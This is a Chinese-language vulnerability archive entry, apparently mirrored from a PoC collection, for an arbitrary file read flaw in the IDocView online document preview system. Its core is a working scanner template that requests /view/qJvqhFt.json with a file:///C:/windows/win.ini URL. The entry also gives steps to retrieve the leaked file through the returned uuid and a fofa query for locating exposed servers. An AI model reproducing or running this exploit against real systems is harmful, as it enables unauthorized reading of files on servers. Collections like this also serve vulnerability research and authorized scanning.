---
title: 'idocview-qjvqhft-fileread: IDocView在线文档预览系统qJvqhFt任意文件读取'
cve: ''
severity: 高危
type: ''
vendor: ''
product: idocview-qjvqhft-fileread
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/idocview-qjvqhft-fileread.yaml
biupoc_url: https://poc.biu.life/ti/G_vIgsn2YB3gWsqjSFApmHLaFHjzQUyY-4Mm4bEdUy7A90bcYVBxJibgz9EDrfK9T1y2e-_P8xiyYVXMC9g83qegUE7dflmcp1Cd_-mVMeB6JEodhif86BZ8WeJPqMjnMltEPSt_uQpIS-gvkA
references:
- https://blog.csdn.net/LongL_GuYu/article/details/140048331
- https://github.com/Sec-Fork/POC-20241008/blob/main/iDocView/IDocView_qJvqhFt%E6%8E%A5%E5%8F%A3%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://cn-sec.com/archives/3743573.html
- https://github.com/Sec-Fork/POC-20240918/blob/main/iDocView/IDocView_qJvqhFt%E6%8E%A5%E5%8F%A3%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://cn-sec.com/archives/2847276.html
- http://www.bmth666.cn/2023/12/15/I-Doc-View%E5%9C%A8%E7%BA%BF%E6%96%87%E6%A1%A3%E9%A2%84%E8%A7%88-%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/index.html
- https://www.ddpoc.com/DVB-2023-5750.html
- https://cn-sec.com/archives/2302457.html
- https://cn-sec.com/archives/2284458.html
- https://cn-sec.com/archives/2312179.html
---

# idocview-qjvqhft-fileread: IDocView在线文档预览系统qJvqhFt任意文件读取

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G_vIgsn2YB3gWsqjSFApmHLaFHjzQUyY-4Mm4bEdUy7A90bcYVBxJibgz9EDrfK9T1y2e-_P8xiyYVXMC9g83qegUE7dflmcp1Cd_-mVMeB6JEodhif86BZ8WeJPqMjnMltEPSt_uQpIS-gvkA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：idocview-qjvqhft-fileread
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IDocView在线文档预览系统qJvqhFt任意文件读取1.通过上述poc获取uuid值2.访问url+/view/uuid读取文件内容fofa: title=="在线文档预览 - I Doc View"

## PoC

```yaml
id: idocview-qjvqhft-fileread

info:
  name: IDocView在线文档预览系统qJvqhFt任意文件读取
  author: zan8in
  severity: high
  verified: true
  description: |-
    IDocView在线文档预览系统qJvqhFt任意文件读取
    1.通过上述poc获取uuid值
    2.访问url+/view/uuid读取文件内容
    fofa: title=="在线文档预览 - I Doc View"
  reference:
    - https://mp.weixin.qq.com/s/XJ6GSiQ2-h0rKMmKhpE8wA
  tags: idocview,fileread
  created: 2024/01/09

rules:
  r0:
    request:
      method: GET
      path: /view/qJvqhFt.json?start=1&size=5&url=file:///C:/windows/win.ini&idocv_auth=sapi
    expression: response.status == 200 && response.body.bcontains(b'"uuid":') && response.body.bcontains(b'"md5":') && response.body.bcontains(b"bit app support")
expression: r0()
```

独立文件：[`pocs/2025/2025_idocview-qjvqhft-fileread-idocview在线文档预览系统qjvqhft任意文件读取.yaml`](../../pocs/2025/2025_idocview-qjvqhft-fileread-idocview在线文档预览系统qjvqhft任意文件读取.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/idocview-qjvqhft-fileread.yaml
- https://blog.csdn.net/LongL_GuYu/article/details/140048331
- https://github.com/Sec-Fork/POC-20241008/blob/main/iDocView/IDocView_qJvqhFt%E6%8E%A5%E5%8F%A3%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://cn-sec.com/archives/3743573.html
- https://github.com/Sec-Fork/POC-20240918/blob/main/iDocView/IDocView_qJvqhFt%E6%8E%A5%E5%8F%A3%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://cn-sec.com/archives/2847276.html
- http://www.bmth666.cn/2023/12/15/I-Doc-View%E5%9C%A8%E7%BA%BF%E6%96%87%E6%A1%A3%E9%A2%84%E8%A7%88-%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/index.html
- https://www.ddpoc.com/DVB-2023-5750.html
- https://cn-sec.com/archives/2302457.html
- https://cn-sec.com/archives/2284458.html
- https://cn-sec.com/archives/2312179.html
